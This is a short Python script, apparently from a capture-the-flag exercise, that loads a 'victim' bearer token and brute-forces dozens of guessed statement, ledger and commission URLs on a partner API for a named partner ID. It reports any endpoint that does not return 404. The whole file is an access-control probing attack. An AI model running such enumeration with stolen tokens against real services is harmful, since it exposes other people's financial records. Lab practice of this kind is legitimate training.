import urllib.request, urllib.error, json, sys, os
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
WS="/tmp/argus_ctf_ferrymoor"
tok=open(os.path.join(WS,"victim_token.txt")).read().strip()
def get(path):
    r=urllib.request.Request(BASE+path, headers={"Authorization":"Bearer "+tok,"Accept":"application/json"})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode()[:300]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:300]
    except Exception as e:
        return "ERR", str(e)[:120]

months=["2025-09","2025-10","2025-11","2025-12","2026-01"]
P="PA-3RYPFXUC"
# candidate statement endpoints
paths=[]
for m in months[:2]:
    cands=[m, f"{P}-{m}", f"{P}_{m}", f"{P}:{m}", f"st-{P}-{m}", f"st_{P}_{m}", f"stmt-{P}-{m}",
           f"{P}/{m}", f"{P}%2F{m}", f"{m}-{P}", f"STR-{m}", f"ST-{m}", f"st-{m}", f"statement-{m}",
           f"{P}{m}", f"{m}{P}", f"ref-{m}", f"{P}-statement-{m}"]
    for c in cands:
        paths.append("/api/partner/v1/statement/"+c)
    # query forms
    paths.append(f"/api/partner/v1/statement?month={m}")
    paths.append(f"/api/partner/v1/statement?month={m}&partner={P}")
    paths.append(f"/api/partner/v1/statement?ref={m}")
    paths.append(f"/api/partner/v1/statement?list_ref={m}")
    paths.append(f"/api/partner/v1/statement?period={m}")
# listing endpoints
for p in ["/api/partner/v1/statements","/api/partner/v1/statements?partner="+P,
          "/api/partner/v1/ledger","/api/partner/v1/commissions/2025-09",
          "/api/partner/v1/commissions?partner="+P+"&detail=1",
          "/api/partner/v1/commissions?partner="+P+"&full=1",
          "/api/partner/v1/commissions?partner="+P+"&expand=statement",
          "/api/partner/v1/commissions?partner="+P+"&include=ref"]:
    paths.append(p)
for p in paths:
    s,b=get(p)
    if s!=404:
        print(f"{s} {p} -> {b[:220]}")
print("done", len(paths), "probes")
